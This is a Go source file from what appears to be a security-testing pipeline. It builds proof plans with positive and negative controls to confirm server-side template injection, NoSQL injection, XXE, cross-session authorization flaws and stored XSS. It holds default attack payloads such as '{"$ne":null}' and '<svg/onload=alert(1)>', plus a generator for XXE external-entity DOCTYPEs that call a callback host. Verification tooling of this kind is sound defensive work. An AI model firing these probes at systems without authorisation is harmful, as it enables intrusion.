package pipeline

import (
	"encoding/xml"
	"fmt"
	"io"
	"regexp"
	"strings"
)

func planSSTI(c Candidate) (ProofPlan, error) {
	payload, marker := sstiPayload(c)
	pos, err := positiveChain(c, payload)
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := negativeChain(c)
	if err != nil {
		return ProofPlan{}, err
	}
	return ProofPlan{
		Positive: pos,
		Negative: neg,
		PositiveChecks: []Check{
			{Kind: CheckStatusEq, Value: "200"},
			{Kind: CheckBodyContains, Value: marker},
		},
		NegativeChecks: []Check{
			{Kind: CheckBodyNotContains, Value: marker},
		},
		Payload: payload,
		Summary: fmt.Sprintf("server-side template evaluation of %q at %s yielding %q", payload, c.Point, marker),
	}, nil
}

func sstiPayload(c Candidate) (payload, marker string) {
	payload = c.Hint["payload"]
	if payload == "" {
		switch strings.ToLower(strings.TrimSpace(c.Hint["engine"])) {
		case "freemarker", "spring", "spel", "mako", "jsp", "el":
			payload = "${7*7}"
		case "erb", "rails", "ruby":
			payload = "<%= 7*7 %>"
		default:
			payload = "{{7*7}}"
		}
	}
	marker = c.Hint["marker"]
	if marker == "" {
		marker = "49"
	}
	return payload, marker
}

func planNoSQLi(c Candidate) (ProofPlan, error) {
	_, steps, idx, err := sqliTargetRequest(c)
	if err != nil {
		return ProofPlan{}, err
	}
	payload := hintOr(c, "payload", `{"$ne":null}`)
	const baselineName, probeName = "nosqli-baseline", "nosqli-probe"
	pos, err := probeChain(c, steps, idx, []chainProbe{
		{name: baselineName, control: true},
		{name: probeName, payload: payload, mutate: true},
	})
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := probeChain(c, steps, idx, []chainProbe{
		{name: baselineName, control: true},
		{name: probeName, control: true},
	})
	if err != nil {
		return ProofPlan{}, err
	}
	ignore := []string{payload}
	marker := strings.TrimSpace(c.Hint["marker"])
	posChecks := []Check{
		{Kind: CheckStatusEq, Value: "200", Step: probeName},
		{Kind: CheckResponseDiffersFrom, Step: probeName, OtherStep: baselineName, Ignore: ignore},
	}
	if marker != "" {
		posChecks = append(posChecks, Check{Kind: CheckBodyContains, Value: marker, Step: probeName})
	}
	negChecks := []Check{
		{Kind: CheckResponseEqualsFrom, Step: probeName, OtherStep: baselineName, Ignore: ignore},
	}
	if marker != "" {
		negChecks = append(negChecks, Check{Kind: CheckBodyNotContains, Value: marker, Step: probeName})
	}
	return ProofPlan{
		Positive:       pos,
		Negative:       neg,
		PositiveChecks: posChecks,
		NegativeChecks: negChecks,
		Payload:        payload,
		Summary:        fmt.Sprintf("NoSQL injection operator payload %q at %s changes the response versus baseline", payload, c.Point),
	}, nil
}

func planXXE(c Candidate, ctx PlanContext) (ProofPlan, error) {
	if c.Point == "" {
		c.Point = "body"
	}
	if c.Point != "body" {
		return ProofPlan{}, fmt.Errorf("xxe contract expects point %q (whole XML body), got %q", "body", c.Point)
	}
	steps := effectiveSteps(c)
	idx, err := targetStepIndex(c, steps)
	if err != nil {
		return ProofPlan{}, err
	}
	cbPath := "/cb/" + ctx.Token
	cbURL := strings.TrimRight(ctx.CallbackBase, "/") + cbPath
	payload := c.Hint["payload"]
	if strings.TrimSpace(payload) == "" {
		payload, err = injectXXEDTD(steps[idx].Request.Body, cbURL)
		if err != nil {
			return ProofPlan{}, err
		}
	} else {
		payload = strings.ReplaceAll(payload, "{{callback}}", cbURL)
		payload = strings.ReplaceAll(payload, "{{callback_path}}", cbPath)
	}
	pos, err := positiveChain(c, payload)
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := negativeChain(c)
	if err != nil {
		return ProofPlan{}, err
	}
	return ProofPlan{
		Positive: pos,
		Negative: neg,
		PositiveChecks: []Check{
			{Kind: CheckCallbackHit, Value: cbPath},
		},
		NegativeChecks: []Check{
			{Kind: CheckCallbackNotHit, Value: cbPath},
		},
		Payload: payload,
		Summary: fmt.Sprintf("XXE external parameter entity fetch of %q at XML body", cbURL),
	}, nil
}

var xmlTagRe = regexp.MustCompile(`(?s)<\s*([A-Za-z_][A-Za-z0-9_.:-]*)(?:\s|>|/)`)

func injectXXEDTD(body, callbackURL string) (string, error) {
	if strings.TrimSpace(body) == "" {
		return xxeDTD("root", callbackURL) + "<root/>", nil
	}
	dec := xml.NewDecoder(strings.NewReader(body))
	root := ""
	for {
		tok, err := dec.Token()
		if err == io.EOF {
			break
		}
		if err != nil {
			return "", fmt.Errorf("xxe: captured body is not valid XML: %w", err)
		}
		if root == "" {
			if se, ok := tok.(xml.StartElement); ok {
				root = se.Name.Local
			}
		}
	}
	if root == "" {
		return "", fmt.Errorf("xxe: captured body has no root element")
	}
	loc := xmlTagRe.FindStringSubmatchIndex(body)
	if loc == nil {
		return "", fmt.Errorf("xxe: cannot locate root element %q", root)
	}
	start := loc[0]
	rawRoot := body[loc[2]:loc[3]]
	doctypeRe := regexp.MustCompile(`(?i)<!doctype`)
	if dl := doctypeRe.FindStringIndex(body[:start]); dl != nil {
		// Replace an existing prolog DOCTYPE with our parameter-entity DTD.
		body = body[:dl[0]] + body[start:]
		start = dl[0]
	}
	dtd := xxeDTD(rawRoot, callbackURL)
	return body[:start] + dtd + body[start:], nil
}

func xxeDTD(root, callbackURL string) string {
	escaped := strings.NewReplacer("&", "&amp;", `"`, "&quot;", "<", "&lt;", ">", "&gt;").Replace(callbackURL)
	return fmt.Sprintf(`<!DOCTYPE %s [<!ENTITY %% xxe SYSTEM "%s"> %%xxe;]>`, root, escaped)
}

func planAuthz(c Candidate) (ProofPlan, error) {
	steps := effectiveSteps(c)
	if len(steps) < 2 {
		return ProofPlan{}, fmt.Errorf("authz contract needs a chain with at least two steps (baseline and target session)")
	}
	targetIdx, err := targetStepIndex(c, steps)
	if err != nil {
		return ProofPlan{}, err
	}
	baselineSel := strings.TrimSpace(c.Hint["baseline_step"])
	if baselineSel == "" {
		if targetIdx == 0 {
			baselineSel = "#2"
		} else {
			baselineSel = "#1"
		}
	}
	baselineIdx, err := resolveStepSelector(baselineSel, steps)
	if err != nil {
		return ProofPlan{}, fmt.Errorf("authz baseline_step: %w", err)
	}
	if baselineIdx == targetIdx {
		return ProofPlan{}, fmt.Errorf("authz baseline_step resolves to target step")
	}
	if strings.TrimSpace(steps[baselineIdx].Session) == strings.TrimSpace(steps[targetIdx].Session) {
		return ProofPlan{}, fmt.Errorf("authz needs different session profiles on baseline and target steps")
	}
	posSteps := cloneSteps(steps)
	baselineName := stepName(posSteps[baselineIdx], baselineIdx)
	targetName := stepName(posSteps[targetIdx], targetIdx)
	negSteps := cloneSteps(steps)
	negSteps[targetIdx].Session = negSteps[baselineIdx].Session

	ignore := splitHintList(c.Hint["ignore"])
	posChecks := []Check{
		{Kind: CheckResponseDiffersFrom, Step: targetName, OtherStep: baselineName, Ignore: ignore},
	}
	marker := strings.TrimSpace(c.Hint["marker"])
	markerTarget := false
	if marker != "" {
		markerStepSel := strings.TrimSpace(c.Hint["marker_step"])
		markerStep := targetName
		if markerStepSel != "" {
			mi, err := resolveStepSelector(markerStepSel, steps)
			if err != nil {
				return ProofPlan{}, fmt.Errorf("authz marker_step: %w", err)
			}
			markerStep = stepName(steps[mi], mi)
		}
		posChecks = append(posChecks, Check{Kind: CheckBodyContains, Value: marker, Step: markerStep})
		markerTarget = markerStep == targetName
	}
	negChecks := []Check{
		{Kind: CheckResponseEqualsFrom, Step: targetName, OtherStep: baselineName, Ignore: ignore},
	}
	if marker != "" && markerTarget {
		negChecks = append(negChecks, Check{Kind: CheckBodyNotContains, Value: marker, Step: targetName})
	}
	return ProofPlan{
		Positive:       Chain{Steps: posSteps},
		Negative:       Chain{Steps: negSteps},
		PositiveChecks: posChecks,
		NegativeChecks: negChecks,
		Summary:        fmt.Sprintf("cross-session authorization differential: step %q as %q differs from baseline step %q as %q", targetName, steps[targetIdx].Session, baselineName, steps[baselineIdx].Session),
	}, nil
}

func splitHintList(raw string) []string {
	if strings.TrimSpace(raw) == "" {
		return nil
	}
	parts := strings.FieldsFunc(raw, func(r rune) bool { return r == ',' || r == '\n' || r == ';' })
	out := make([]string, 0, len(parts))
	for _, p := range parts {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

func planStoredXSS(c Candidate) (ProofPlan, error) {
	if strings.TrimSpace(c.Hint["state_command"]) == "" {
		return ProofPlan{}, fmt.Errorf("stored_xss contract needs hint.state_command (server-side storage probe)")
	}
	payload := hintOr(c, "payload", `<svg/onload=alert(1)>`)
	pos, err := positiveChain(c, payload)
	if err != nil {
		return ProofPlan{}, err
	}
	neg, err := negativeChain(c)
	if err != nil {
		return ProofPlan{}, err
	}
	return ProofPlan{
		Positive: pos,
		Negative: neg,
		PositiveChecks: []Check{
			{Kind: CheckStatusEq, Value: "200"},
			{Kind: CheckBodyContains, Value: payload},
		},
		NegativeChecks: []Check{
			{Kind: CheckBodyNotContains, Value: payload},
		},
		Payload: payload,
		Summary: fmt.Sprintf("stored XSS payload %q rendered at %s with server-side state proof", payload, c.Point),
	}, nil
}
